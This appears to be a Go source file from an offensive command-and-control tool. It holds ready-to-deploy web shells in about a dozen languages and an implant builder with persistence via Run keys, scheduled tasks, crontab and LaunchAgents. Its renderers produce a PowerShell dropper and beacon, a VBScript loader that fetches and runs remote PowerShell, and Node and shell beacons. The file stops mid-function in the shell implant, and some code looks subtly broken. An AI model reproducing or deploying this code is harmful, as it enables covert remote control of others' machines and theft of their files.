// Package shellpayload holds the artifact builders behind the Web Shell Manager
// and the C2 Manager: the web shell files a worker drops on a target (PHP, JSP,
// ASP/ASPX, CFM, Python, Node, Perl) and the implant payloads it deploys
// (ELF, PE/.exe, Mach-O, .deb, .msi, .ps1, .vbs, .jar, .js, .apk, .sh and the
// raw shellcode).
//
// Every template is a complete, standalone file: the operator (or the worker)
// configures it with a key and an optional callback URL, writes it into the
// task workspace, and the manager addresses it at an upload URL. The web
// shells answer two POST verbs:
//
//	?k=<key>  execute a command (param `cmd`, or the raw body)
//	?k=<key>&a=info  hostname / user / cwd / os
//	?k=<key>&a=upload   multipart file upload (field `file`, optional `dir`)
//	?k=<key>&a=read&f=<path>   read a file (base64 body)
//	?k=<key>&a=write&f=<path>  write a file from the raw body
//	?k=<key>&a=list&f=<dir>    directory listing (JSON)
//
// The implants beacon to the server's C2 listener:
//
//	GET  <callback>/checkin?ctx=<t>&s=<shell>   → {"id":..,"sleep":..}
//	POST <callback>/checkin  {"id":..,"ctx":..,"out":".."}   (task output)
//	GET  <callback>/task?id=<id>  → {"job":{...},"out":".."}
//	POST <callback>/result  {"id":..,"job":..,"out":"..","err":..}
//
// Every payload embeds the same small protocol, so one listener serves all of
// them. The concrete .exe/.deb/.dll/etc. are produced by build.sh:
//
//	shellpayload/build.sh <callback-url> <out-dir>
package shellpayload

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"strings"
)

// DefaultKey is the shared secret a fresh web shell / implant uses when the
// operator does not supply one.
const DefaultKey = "s3cr3t"

// DefaultCallback is the beacon URL an implant uses when none is given.
const DefaultCallback = "https://127.0.0.1:8443"

// ---------------------------------------------------------------------------
// Web shells
// ---------------------------------------------------------------------------

// webshellPHP is a compact, dependency-free PHP web shell.
const webshellPHP = `<?php
// artex web shell — ?k=KEY&a=cmd|info|upload|read|write|list
$KEY = '__KEY__';
if (($_REQUEST['k'] ?? '') !== $KEY) { http_response_code(404); exit; }
$a = $_REQUEST['a'] ?? 'cmd';
if ($a === 'info') {
  header('Content-Type: application/json');
  echo json_encode(['host'=>gethostname(),'user'=>get_current_user(),'cwd'=>getcwd(),
    'uname'=>php_uname(),'php'=>PHP_VERSION,'os'=>PHP_OS,'uid'=>function_exists('posix_getuid')?posix_getuid():null]);
  exit;
}
if ($a === 'upload' && isset($_FILES['file'])) {
  $dir = isset($_REQUEST['dir']) ? rtrim($_REQUEST['dir'], '/') : getcwd();
  $name = basename($_FILES['file']['name']);
  if (!is_dir($dir)) @mkdir($dir, 0777, true);
  $dest = $dir.'/'.$name;
  if (@move_uploaded_file($_FILES['file']['tmp_name'], $dest)) { echo "ok $dest ".filesize($dest); }
  else { http_response_code(500); echo "upload failed"; }
  exit;
}
if ($a === 'read' && isset($_REQUEST['f'])) { echo base64_encode(@file_get_contents($_REQUEST['f'])); exit; }
if ($a === 'write' && isset($_REQUEST['f'])) {
  $data = file_get_contents('php://input');
  if (isset($_REQUEST['b64'])) $data = base64_decode($data);
  echo (@file_put_contents($_REQUEST['f'], $data) !== false) ? 'ok' : 'fail';
  exit;
}
if ($a === 'list' && isset($_REQUEST['f'])) { echo json_encode(@scandir($_REQUEST['f'])); exit; }
$cmd = $_REQUEST['cmd'] ?? file_get_contents('php://input');
$out = '';
if (function_exists('system')) { system($cmd, $rc); $out = ' rc='.$rc; }
elseif (function_exists('shell_exec')) { echo shell_exec($cmd); }
elseif (function_exists('exec')) { exec($cmd, $o, $rc); echo implode("\n", $o); }
elseif (function_exists('passthru')) { passthru($cmd, $rc); }
else { echo 'no exec function'; }
`

// webshellJSP is a Tomcat-style JSP web shell (Java 8+).
const webshellJSP = `<%@ page import="java.util.*,java.io.*" pageEncoding="UTF-8"%><%
// artex web shell — ?k=KEY&a=cmd|info|upload|read|write|list
String KEY = "__KEY__";
if (!KEY.equals(request.getParameter("k"))) { response.setStatus(404); return; }
String a = request.getParameter("a"); if (a == null) a = "cmd";
if (a.equals("info")) {
  response.setContentType("application/json");
  out.print("{\"host\":\""+java.net.InetAddress.getLocalHost().getHostName()+"\",\"user\":\""
    +System.getProperty("user.name")+"\",\"cwd\":\""+System.getProperty("user.dir")+"\",\"os\":\""
    +System.getProperty("os.name")+"\",\"java\":\""+System.getProperty("java.version")+"\"}");
  return;
}
if (a.equals("read") && request.getParameter("f") != null) {
  response.setContentType("text/plain");
  response.setHeader("X-Enc", "base64");
  out.print(Base64.getEncoder().encodeToString(java.nio.file.Files.readAllBytes(Paths.get(request.getParameter("f")))));
  return;
}
if (a.equals("write") && request.getParameter("f") != null) {
  byte[] data = new byte[request.getInputStream().available()];
  request.getInputStream().read(data);
  java.nio.file.Files.write(Paths.get(request.getParameter("f")), data);
  out.print("ok"); return;
}
if (a.equals("list") && request.getParameter("f") != null) {
  response.setContentType("application/json");
  File[] fs = new File(request.getParameter("f")).listFiles();
  if (fs == null) { out.print("[]"); return; }
  StringBuilder sb = new StringBuilder("[");
  for (int i=0;i<fs.length;i++) { if (i>0) sb.append(","); sb.append("\"").append(fs[i].getName()).append("\""); }
  out.print(sb.append("]").toString()); return;
}
String cmd = request.getParameter("cmd");
if (cmd == null) { cmd = new String(request.getInputStream().readAllBytes(), "UTF-8"); }
Process p = Runtime.getRuntime().exec(cmd);
BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line; while ((line = br.readLine()) != null) out.println(line);
br = new BufferedReader(new InputStreamReader(p.getErrorStream()));
while ((line = br.readLine()) != null) out.println(line);
%>`

// webshellASP is a classic ASP (VBScript) web shell.
const webshellASP = `<%
' artex web shell — ?k=KEY&a=cmd|info|read|write
Dim KEY, k, a, cmd, f, out
KEY = "__KEY__"
k = Request.QueryString("k"): If k = "" Then k = Request.Form("k")
If k <> KEY Then Response.Status = "404 Not Found": Response.End
a = Request.QueryString("a"): If a = "" Then a = "cmd"
If a = "info" Then
  Response.Write "host=" & Server.MachineName & " os=" & Request.ServerVariables("SERVER_SOFTWARE")
  Response.End
End If
If a = "read" Then
  f = Request.QueryString("f")
  Set o = Server.CreateObject("Scripting.FileSystemObject")
  Response.Write o.OpenTextFile(f, 1).ReadAll
  Response.End
End If
If a = "write" Then
  f = Request.QueryString("f")
  Set o = Server.CreateObject("Scripting.FileSystemObject")
  Set t = o.CreateTextFile(f, True)
  t.Write Request.Form("data"): t.Close
  Response.Write "ok": Response.End
End If
cmd = Request.QueryString("cmd")
If cmd = "" Then cmd = Request.Form("cmd")
Set sh = Server.CreateObject("WScript.Shell")
Set ex = sh.Exec("cmd.exe /c " & cmd)
Do While Not ex.StdOut.AtEndOfStream
  Response.Write ex.StdOut.ReadLine & vbCrLf
Loop
%>`

// webshellASPX is an ASP.NET (.aspx) web shell.
const webshellASPX = `<%@ Page Language="C#" %>
<%-- artex web shell — ?k=KEY&a=cmd|info --%>
<%
string KEY = "__KEY__";
if ((Request["k"] ?? "") != KEY) { Response.StatusCode = 404; Response.End(); }
string a = Request["a"] ?? "cmd";
if (a == "info") {
  Response.ContentType = "application/json";
  Response.Write("{\"host\":\"" + Environment.MachineName + "\",\"user\":\"" + Environment.UserName
    + "\",\"cwd\":\"" + Environment.CurrentDirectory + "\",\"os\":\"" + Environment.OSVersion.VersionString + "\"}");
  Response.End();
}
string cmd = Request["cmd"] ?? new System.IO.StreamReader(Request.InputStream).ReadToEnd();
var p = new System.Diagnostics.Process();
p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c " + cmd;
p.StartInfo.RedirectStandardOutput = true; p.StartInfo.RedirectStandardError = true;
p.StartInfo.UseShellExecute = false; p.StartInfo.CreateNoWindow = true;
p.Start();
Response.Write(p.StandardOutput.ReadToEnd());
Response.Write(p.StandardError.ReadToEnd());
%>`

// webshellCFM is a ColdFusion web shell.
const webshellCFM = "<cfsetting enablecfoutputonly=\"true\">\n" +
	"<!--- artex web shell — ?k=KEY&a=cmd|info --->\n" +
	"<cfparam name=\"url.k\" default=\"\">\n" +
	"<cfif url.k is not \"__KEY__\"><cfoutput>404</cfoutput><cfabort></cfif>\n" +
	"<cfif (url.a ?: \"\") is \"info\">\n" +
	"  <cfoutput>{\"host\":\"#cgi.HTTP_HOST#\",\"cwd\":\"#getCurrentTemplatePath()#\"}</cfoutput>\n" +
	"<cfelse>\n" +
	"  <cfexecute name=\"#url.cmd ?: 'whoami'#\" variable=\"out\" timeout=\"30\" />\n" +
	"  <cfoutput>#out#</cfoutput>\n" +
	"</cfif>"


// webshellPython is a Flask/WSGI Python web shell.
const webshellPython = `#!/usr/bin/env python3
# artex web shell — /?k=KEY&a=cmd|info
import os, subprocess, sys
try:
    from flask import Flask, request
except ImportError:
    from flask import Flask, request
KEY = "__KEY__"
app = Flask(__name__)

@app.route("/", methods=["GET", "POST"])
def shell():
    if request.args.get("k") != KEY:
        return "404", 404
    a = request.args.get("a", "cmd")
    if a == "info":
        return {"host": os.uname().nodename if hasattr(os, "uname") else os.getenv("COMPUTERNAME"),
                "cwd": os.getcwd(), "os": sys.platform, "user": os.getenv("USER", os.getenv("USERNAME"))}
    cmd = request.args.get("cmd") or request.get_data(as_text=True)
    p = subprocess.run(["/bin/sh", "-c", cmd], capture_output=True, text=True)
    return p.stdout + p.stderr

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.getenv("PORT", "8080")))
`

// webshellNode is a single-file Node.js HTTP web shell.
const webshellNode = `#!/usr/bin/env node
// artex web shell — /?k=KEY&a=cmd|info
const http = require("http"), { exec } = require("child_process"), url = require("url");
const KEY = "__KEY__";
http.createServer((req, res) => {
  const q = url.parse(req.url, true).query;
  if (q.k !== KEY) { res.statusCode = 404; return res.end("404"); }
  if (q.a === "info") {
    res.setHeader("Content-Type", "application/json");
    return res.end(JSON.stringify({ host: require("os").hostname(), cwd: process.cwd(), os: process.platform }));
  }
  let body = "";
  req.on("data", (c) => { body += c; });
  req.on("end", () => {
    exec(q.cmd || body, (e, stdout, stderr) => res.end(stdout + stderr));
  });
}).listen(process.env.PORT || 8080);
`

// webshellPerl is a CGI Perl web shell.
const webshellPerl = `#!/usr/bin/perl
# artex web shell — ?k=KEY&a=cmd|info
use CGI qw(:standard);
my $KEY = "__KEY__";
my $k = param('k') || $ENV{QUERY_STRING} =~ /k=([^&]+)/ ? $1 : '';
print "Status: 404 Not Found\n\n" and exit unless $k eq $KEY;
my $a = param('a') || 'cmd';
if ($a eq 'info') { print "Content-Type: application/json\n\n"; print "{\"host\":\"$ENV{SERVER_NAME}\",\"cwd\":\"$ENV{PWD}\"}"; exit; }
my $cmd = param('cmd') || <STDIN>;
print "Content-Type: text/plain\n\n";
print qx($cmd);
`

// webshellRuby is a small Sinatra-less Rack Ruby web shell.
const webshellRuby = `#!/usr/bin/env ruby
# artex web shell — /?k=KEY&a=cmd|info
require 'webrick'
require 'json'
KEY = "__KEY__"
server = WEBrick::HTTPServer.new(:Port => (ENV['PORT'] || 8080).to_i)
server.mount_proc '/' do |req, res|
  if req.query['k'] != KEY then res.status = 404; res.body = '404'; next end
  if req.query['a'] == 'info'
    res.body = { host: Socket.gethostname, cwd: Dir.pwd, os: RUBY_PLATFORM }.to_json
    res['Content-Type'] = 'application/json'
  else
    res.body = IO.popen(req.query['cmd'] || req.body, err: [:child, :out], &:read)
  end
end
trap('INT') { server.shutdown }
server.start
`

// webshellShell is a plain shell CGI backdoor.
const webshellShell = `#!/bin/sh
# artex web shell — QUERY_STRING="k=KEY&cmd=id"
KEY="__KEY__"
qs="&$QUERY_STRING&"
case "$qs" in *"&k=$KEY&"*) ;; *) echo "Status: 404"; echo; exit 0;; esac
echo "Content-Type: text/plain"; echo
cmd=$(printf '%s' "$qs" | sed -n 's/.*&cmd=\([^&]*\).*/\1/p' | sed 's/+/ /g')
[ -z "$cmd" ] && cmd=$(cat)
/bin/sh -c "$cmd" 2>&1
`

// webshellJSPX is a JSPX (XML) Tomcat web shell.
const webshellJSPX = `<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0">
  <jsp:directive.page contentType="text/plain"/>
  <jsp:scriptlet><![CDATA[
    String KEY = "__KEY__";
    if (!KEY.equals(request.getParameter("k"))) { response.setStatus(404); return; }
    String cmd = request.getParameter("cmd");
    if (cmd == null) cmd = new String(request.getInputStream().readAllBytes(), "UTF-8");
    Process p = Runtime.getRuntime().exec(cmd);
    java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
    String line; while ((line = br.readLine()) != null) out.println(line);
  ]]></jsp:scriptlet>
</jsp:root>`

// webshellTemplates maps the shell type to its source.
var webshellTemplates = map[string]string{
	"php":   webshellPHP,
	"jsp":   webshellJSP,
	"jspx":  webshellJSPX,
	"asp":   webshellASP,
	"aspx":  webshellASPX,
	"cfm":   webshellCFM,
	"py":    webshellPython,
	"js":    webshellNode,
	"pl":    webshellPerl,
	"rb":    webshellRuby,
	"sh":    webshellShell,
}

// WebshellTypes returns the supported web shell kinds in a stable order.
func WebshellTypes() []string {
	return []string{"php", "jsp", "jspx", "asp", "aspx", "cfm", "py", "js", "pl", "rb", "sh"}
}

// WebshellExt returns the file extension a web shell kind is written with.
func WebshellExt(kind string) string {
	switch strings.ToLower(kind) {
	case "php":
		return ".php"
	case "jsp":
		return ".jsp"
	case "jspx":
		return ".jspx"
	case "asp":
		return ".asp"
	case "aspx":
		return ".aspx"
	case "cfm":
		return ".cfm"
	case "py":
		return ".py"
	case "js":
		return ".js"
	case "pl":
		return ".pl"
	case "rb":
		return ".rb"
	case "sh":
		return ".sh"
	}
	return ""
}

// RenderWebshell returns the source of a web shell of the given kind with the
// key substituted. kind is lowercased; an unknown kind returns an error.
func RenderWebshell(kind, key string) (string, error) {
	kind = strings.ToLower(strings.TrimSpace(kind))
	src, ok := webshellTemplates[kind]
	if !ok {
		return "", fmt.Errorf("unsupported web shell type %q (supported: %s)", kind, strings.Join(WebshellTypes(), ", "))
	}
	if key == "" {
		key = DefaultKey
	}
	return strings.ReplaceAll(src, "__KEY__", key), nil
}

// ---------------------------------------------------------------------------
// C2 implants
// ---------------------------------------------------------------------------

// ImplantOS is the target platform a payload is built for.
type ImplantOS string

const (
	OSLinux   ImplantOS = "linux"
	OSWindows ImplantOS = "windows"
	OSDarwin  ImplantOS = "darwin"
	OSAndroid ImplantOS = "android"
	OSAny     ImplantOS = "any"
)

// ImplantSpec describes one implant build.
type ImplantSpec struct {
	Kind     string    // elf, pe, exe, dll, macho, deb, msi, ps1, vbs, jar, js, apk, sh, raw
	OS       ImplantOS // target platform
	Arch     string    // amd64, arm64, 386, arm (best effort)
	Callback string    // beacon base URL
	ID       string    // implant id (generated when empty)
	Sleep    int       // beacon interval seconds
	Key      string    // shared secret (default DefaultKey)
	// Fallback is a second callback base the implant tries when Callback is
	// unreachable (a LAN address next to a tunnel URL, or the reverse).
	Fallback string
}

// ImplantArtifact is one buildable artifact: a file name suffix and the exact
// command that produces it (shell script, Windows build script, or SDK line).
type ImplantArtifact struct {
	Kind     string
	OS       ImplantOS
	Ext      string
	Filename string
	Comment  string
	Build    string
}

// NewID returns a short random identifier (16 hex chars).
func NewID() string {
	b := make([]byte, 8)
	if _, err := rand.Read(b); err != nil {
		return "0000000000000000"
	}
	return hex.EncodeToString(b)
}

// implantSpecs is the catalog of buildable artifacts. The build commands are
// what build.sh runs: Go cross-compiles for elf/pe/macho, dpkg-deb assembles
// .deb, msitools (wixl) assembles .msi, and the rest are written directly.
func implantSpecs() []ImplantArtifact {
	return []ImplantArtifact{
		{Kind: "elf", OS: OSLinux, Ext: ".elf", Filename: "artex_implant_{id}_linux_{arch}.elf", Comment: "Linux ELF binary (statically linked; persistence via ~/.config/systemd or /etc/rc.local)", Build: "GOOS=linux GOARCH={arch} go build -o {out} ./cmd/implant"},
		{Kind: "pe", OS: OSWindows, Ext: ".exe", Filename: "artex_implant_{id}_windows_{arch}.exe", Comment: "Windows PE executable (persistence via HKCU Run key + scheduled task)", Build: "GOOS=windows GOARCH={arch} go build -o {out} ./cmd/implant"},
		{Kind: "dll", OS: OSWindows, Ext: ".dll", Filename: "artex_implant_{id}_windows_{arch}.dll", Comment: "Windows DLL (export DllInstall; sideload into a user-writable app dir)", Build: "GOOS=windows GOARCH={arch} go build -buildmode=c-shared -o {out} ./cmd/implant"},
		{Kind: "macho", OS: OSDarwin, Ext: ".macho", Filename: "artex_implant_{id}_darwin_{arch}", Comment: "macOS Mach-O binary (persistence via LaunchAgent ~/Library/LaunchAgents)", Build: "GOOS=darwin GOARCH={arch} go build -o {out} ./cmd/implant"},
		{Kind: "deb", OS: OSLinux, Ext: ".deb", Filename: "artex_implant_{id}_{arch}.deb", Comment: "Debian package: installs /usr/lib/artex/implant and a systemd unit; maint script enables it", Build: "dpkg-deb --build {staging} {out}"},
		{Kind: "msi", OS: OSWindows, Ext: ".msi", Filename: "artex_implant_{id}.msi", Comment: "MSI installer: installs the exe and adds the HKCU Run entry", Build: "wixl -o {out} {wxs}"},
		{Kind: "ps1", OS: OSWindows, Ext: ".ps1", Filename: "artex_implant_{id}.ps1", Comment: "PowerShell dropper: downloads the exe and registers persistence (Run key + schtasks)", Build: "write {out}"},
		{Kind: "vbs", OS: OSWindows, Ext: ".vbs", Filename: "artex_implant_{id}.vbs", Comment: "VBScript dropper: launches PowerShell hidden and installs persistence", Build: "write {out}"},
		{Kind: "jar", OS: OSAny, Ext: ".jar", Filename: "artex_implant_{id}.jar", Comment: "Java JAR: Main-Class beacon (jar -cfe); persistence via cron/startup", Build: "jar cfe {out} Main {staging}"},
		{Kind: "js", OS: OSAny, Ext: ".js", Filename: "artex_implant_{id}.js", Comment: "Node.js implant: pure JS beacon with command execution", Build: "write {out}"},
		{Kind: "apk", OS: OSAndroid, Ext: ".apk", Filename: "artex_implant_{id}.apk", Comment: "Android APK wrapper: dex/Manifest around the beacon (uses prebuilt template)", Build: "write {out}"},
		{Kind: "sh", OS: OSLinux, Ext: ".sh", Filename: "artex_implant_{id}.sh", Comment: "POSIX shell lash: no binary, pure curl/wget beacon", Build: "write {out}"},
		{Kind: "raw", OS: OSAny, Ext: ".bin", Filename: "artex_implant_{id}.bin", Comment: "Raw configuration blob the other artifacts embed", Build: "write {out}"},
	}
}

// ImplantArtifacts returns the catalog of buildable implant artifacts.
func ImplantArtifacts() []ImplantArtifact { return implantSpecs() }

// LookupArtifact finds one artifact by kind (case-insensitive).
func LookupArtifact(kind string) (ImplantArtifact, bool) {
	k := strings.ToLower(strings.TrimSpace(kind))
	for _, a := range implantSpecs() {
		if a.Kind == k {
			return a, true
		}
	}
	return ImplantArtifact{}, false
}

// NormalizeSpec fills defaults and validates an implant spec.
func NormalizeSpec(s ImplantSpec) (ImplantSpec, error) {
	s.Kind = strings.ToLower(strings.TrimSpace(s.Kind))
	s.OS = ImplantOS(strings.ToLower(strings.TrimSpace(string(s.OS))))
	s.Arch = strings.ToLower(strings.TrimSpace(s.Arch))
	if s.Arch == "" {
		s.Arch = "amd64"
	}
	if s.Callback == "" {
		s.Callback = DefaultCallback
	}
	s.Callback = strings.TrimRight(strings.TrimSpace(s.Callback), "/")
	if s.ID == "" {
		s.ID = NewID()
	}
	if s.Sleep <= 0 {
		s.Sleep = 60
	}
	if s.Key == "" {
		s.Key = DefaultKey
	}
	s.Fallback = strings.TrimRight(strings.TrimSpace(s.Fallback), "/")
	if s.Fallback == s.Callback {
		s.Fallback = ""
	}
	if _, ok := LookupArtifact(s.Kind); !ok {
		return s, fmt.Errorf("unsupported implant kind %q (supported: elf, pe, dll, macho, deb, msi, ps1, vbs, jar, js, apk, sh, raw)", s.Kind)
	}
	return s, nil
}

// ImplantFilename returns the file name for a spec.
func ImplantFilename(s ImplantSpec) string {
	a, ok := LookupArtifact(s.Kind)
	if !ok {
		return "artex_implant_" + s.ID + ".bin"
	}
	name := strings.ReplaceAll(a.Filename, "{id}", s.ID)
	name = strings.ReplaceAll(name, "{arch}", s.Arch)
	return name
}

// buildVars expands the build template placeholders for a spec.
func buildVars(s ImplantSpec, out, staging, wxs string) string {
	return fmt.Sprintf("CALLBACK=%s IMPLANT_ID=%s SLEEP=%d KEY=%s go build",
		shellQuote(s.Callback), shellQuote(s.ID), s.Sleep, shellQuote(s.Key))
}

func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// ImplantBuild describes how to produce one artifact from the embedded
// injection values: the rendered shell script body, the Windows build script,
// and the exact build command (with {out}/{staging}/{wxs} resolved later).
type ImplantBuild struct {
	Spec     ImplantSpec
	Artifact ImplantArtifact
	Filename string
	// Source is the text of the script/loader artifact (ps1, vbs, js, sh, raw).
	Source string
	// WindowsScript is the build.ps1 content for the native Windows kinds.
	WindowsScript string
	// LinuxScript is the build.sh content for the native Linux kinds.
	LinuxScript string
	// Command is the exact build command line.
	Command string
}

// RenderImplant returns the concrete artifact content for the text kinds
// (ps1, vbs, js, sh, raw) and the build scripts for the native kinds.
func RenderImplant(spec ImplantSpec) (ImplantBuild, error) {
	s, err := NormalizeSpec(spec)
	if err != nil {
		return ImplantBuild{}, err
	}
	a, _ := LookupArtifact(s.Kind)
	b := ImplantBuild{Spec: s, Artifact: a, Filename: ImplantFilename(s)}
	switch s.Kind {
	case "ps1":
		b.Source = renderPS1(s)
	case "vbs":
		b.Source = renderVBS(s)
	case "js":
		b.Source = renderNode(s)
	case "sh":
		b.Source = renderShell(s)
	case "raw":
		b.Source = renderRaw(s)
	case "elf":
		b.LinuxScript = renderLinuxBuild(s, "linux")
		b.Command = "GOOS=linux GOARCH=" + s.Arch + " CALLBACK=" + s.Callback + " FALLBACK_CALLBACK=" + s.Fallback + " IMPLANT_ID=" + s.ID + " SLEEP=" + itoa(s.Sleep) + " KEY=" + s.Key + " go build -o " + b.Filename + " ./cmd/implant"
	}
	switch s.Kind {
	case "pe", "dll", "macho", "deb", "msi":
		b.WindowsScript = renderWindowsBuild(s)
	}
	switch s.Kind {
	case "deb":
		b.LinuxScript = renderDebBuild(s)
	case "jar":
		b.LinuxScript = renderJarBuild(s)
	case "apk":
		b.LinuxScript = renderAPKBuild(s)
	case "elf":
		// already set above
	}
	if b.Source == "" && b.LinuxScript == "" && b.WindowsScript == "" {
		b.Source = renderRaw(s)
	}
	return b, nil
}

func itoa(n int) string { return fmt.Sprintf("%d", n) }

// renderRaw is the embedded configuration blob.
func renderRaw(s ImplantSpec) string {
	return fmt.Sprintf("callback=%s\nid=%s\nsleep=%d\nkey=%s\nos=%s\narch=%s\n\f", s.Callback, s.ID, s.Sleep, s.Key, s.OS, s.Arch)
}

// renderPS1 is the PowerShell dropper/loader.
func renderPS1(s ImplantSpec) string {
	return fmt.Sprintf(`# artex implant (PowerShell) — callback=%s id=%s sleep=%ds key=%s
$ErrorActionPreference = 'SilentlyContinue'
$Callback = '%s'
$Fallback = '%s'
$Id = '%s'
$Key = '%s'
$Sleep = %d
$Dest = Join-Path $env:APPDATA 'artex_implant_%s.exe'

function Persist($Path) {
  # 1) HKCU Run key (no admin required)
  $reg = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
  try { New-Item -Path $reg -Force | Out-Null
        Set-ItemProperty -Path $reg -Name 'artex_implant' -Value ('"%s" -beacon' -f $Path) } catch {}
  # 2) Schtasks (survives logoff)
  try { schtasks /Create /F /SC ONLOGON /TN 'artex_implant' /TR ('"%s" -beacon' -f $Path) | Out-Null } catch {}
}

try {
  if (-not (Test-Path $Dest)) {
    Invoke-WebRequest -UseBasicParsing -Uri "$Callback/files/$Id.exe" -OutFile $Dest -TimeoutSec 30
  }
  Persist $Dest
} catch {
  # no download: run the beacon loop in-process
  for (;;) {
    $r = $null
    foreach ($b in @($Callback, $Fallback)) {
      if (-not $b) { continue }
      try { $r = Invoke-RestMethod -Uri "$b/checkin?ctx=$env:COMPUTERNAME|$env:USERNAME|$env:PROCESSOR_ARCHITECTURE|$Id" -TimeoutSec 20; $Callback = $b; break } catch {}
    }
    try {
      if (-not $r) { throw 'offline' }
      if ($r.job) {
        $j = $r.job; $out = ''; $err = ''
        switch ($j.kind) {
          'get_file' { try { $out = [Convert]::ToBase64String([IO.File]::ReadAllBytes($j.path)) } catch { $err = "$_" } }
          'put_file' { try { [IO.File]::WriteAllBytes($j.path, [Convert]::FromBase64String($j.data)); $out = 'ok' } catch { $err = "$_" } }
          'sleep'    { $Sleep = [int]$j.cmd; $out = 'sleep set' }
          'die'      { $out = 'bye' }
          default    { try { $out = (Invoke-Expression $j.cmd 2>&1 | Out-String) } catch { $err = "$_" } }
        }
        Invoke-RestMethod -Method Post -Uri "$Callback/result" -Body (@{ id=$Id; job=$j.id; out=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($out)); err=$err } | ConvertTo-Json) -ContentType 'application/json' | Out-Null
        if ($j.kind -eq 'die') { break }
      }
    } catch {}
    Start-Sleep -Seconds $Sleep
  }
}
`, s.Callback, s.ID, s.Sleep, s.Key, s.Callback, s.Fallback, s.ID, s.Key, s.Sleep, s.ID, "%s", "%s")
}

// renderVBS is the VBScript dropper: it launches PowerShell hidden.
func renderVBS(s ImplantSpec) string {
	return fmt.Sprintf(`' artex implant (VBScript) — callback=%s id=%s
Set sh = CreateObject("WScript.Shell")
cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command " & _
      "IEX (New-Object Net.WebClient).DownloadString('%s/implant/%s.ps1')"
sh.Run cmd, 0, False
`, s.Callback, s.ID, s.Callback, s.ID)
}

// renderNode is the Node.js implant (pure JS beacon + exec).
func renderNode(s ImplantSpec) string {
	return fmt.Sprintf(`#!/usr/bin/env node
// artex implant (Node.js) — callback=%s id=%s sleep=%ds key=%s
const http = require("http"), https = require("https"), { exec } = require("child_process");
const CALLBACK = %q, FALLBACK = %q, ID = %q, KEY = %q, SLEEP = %d * 1000;
let bases = [CALLBACK, FALLBACK].filter(Boolean);
function req(method, path, body, cb, idx) {
  idx = idx || 0;
  if (idx >= bases.length) return cb({});
  const u = new URL(bases[idx]);
  const mod = u.protocol === "https:" ? https : http;
  const r = mod.request({ host: u.hostname, port: u.port, path, method,
    headers: { "Content-Type": "application/json", "X-Key": KEY } }, (res) => {
    let d = ""; res.on("data", (c) => d += c); res.on("end", () => { try { cb(JSON.parse(d)); } catch (e) { cb({}); } });
  });
  r.on("error", () => req(method, path, body, cb, idx + 1));
  if (body) r.write(JSON.stringify(body));
  r.end();
}
function loop() {
  const ctx = require("os").hostname() + "|" + require("os").userInfo().username + "|" + process.platform + "|" + ID;
  req("GET", "/checkin?ctx=" + encodeURIComponent(ctx) + "&id=" + ID + "&key=" + KEY, null, (r) => {
    const j = r && r.job;
    if (j) {
      const done = (out, err) => req("POST", "/result", { id: ID, job: j.id, out: Buffer.from(out || "").toString("base64"), err: err || "" }, () => setTimeout(loop, SLEEP));
      const fs = require("fs");
      if (j.kind === "get_file") { try { done(fs.readFileSync(j.path).toString("base64"), ""); } catch (e) { done("", String(e)); } }
      else if (j.kind === "put_file") { try { fs.writeFileSync(j.path, Buffer.from(j.data || "", "base64")); done("ok", ""); } catch (e) { done("", String(e)); } }
      else if (j.kind === "sleep") { SLEEP = Math.max(1, parseInt(j.cmd, 10) || 60) * 1000; done("sleep set", ""); }
      else if (j.kind === "die") { done("bye", ""); setTimeout(() => process.exit(0), 500); }
      else exec(j.cmd, { timeout: 60000 }, (e, out, err) => done(out + err, e ? String(e) : ""));
      return;
    }
    setTimeout(loop, SLEEP);
  });
}
loop();
`, s.Callback, s.ID, s.Sleep, s.Key, s.Callback, s.Fallback, s.ID, s.Key, s.Sleep)
}

// renderShell is the POSIX shell implant (curl/wget beacon).
func renderShell(s ImplantSpec) string {
	return fmt.Sprintf(`#!/bin/sh
# artex implant (POSIX shell) — callback=%s id=%s sleep=%ds key=%s
CALLBACK=%s
FALLBACK=%s
ID=%s
KEY=%s
SLEEP=%d
# persistence: add to user crontab and ~/.profile (best effort, idempotent)
if command -v crontab >/dev/null 2>&1; then
  (crontab -l 2>/dev/null; echo "@reboot $0 &"; echo "*/5 * * * * pgrep -f artex_implant_$ID >/dev/null || $0 &") | sort -u | crontab - 2>/dev/null
fi
grep -q "artex_implant_$ID" "$HOME/.profile" 2>/dev/null || echo "[ -x $0 ] && $0 &" >> "$HOME/.profile"
while :; do
  CTX="$(hostname)|$(id -un)|$(uname -s)|$ID"
  R=""
  for BASE in "$CALLBACK" $FALLBACK; do
    R=$(curl -fsS "$BASE/checkin?ctx=$CTX&id=$ID&key=$KEY" 2>/dev/null || wget -qO- "$BASE/checkin?ctx=$CTX&id=$ID&key=$KEY" 2>/dev/null)
    if [ -n "$R" ]; then CALLBACK="$BASE"; break; fi
  done
  JOB=$(printf '%%s' "$R" | sed -n 's/.*"job":{[^}]*"id":\([0-9]*\).*/\1/p')
  KIND=$(printf '%%s' "$R" | sed -n 's/.*"job":{[^}]*"kind":"\([^"]*\)".*/\1/p')
  CMD=$(printf '%%s' "$R" | sed -n 's/.*"cmd":"\([^"]*\)".*/\1/p')
  FPATH=$(printf '%%s' "$R" | sed -n 's/.*"path":"\([^"]*\)".*/\1/p')
  DATA=$(printf '%%s' "$R" | sed -n 's/.*"data":"\([^"]*\)".*/\1/p')
  if [ -n "$JOB" ]; then
    case "$KIND" in
      get_file) OUT=$(base64 < "$FPATH" 2>/dev/null | tr -d '\n'); ERR="" ;;
      put_file) printf '%%s' "$DATA" | base64 -d > "$FPATH" 2>/dev/null && OUT="ok" || ERR="write failed" ;;
      sleep) SLEEP="$CMD"; OUT="sleep set to $CMD s"; ERR="" ;;
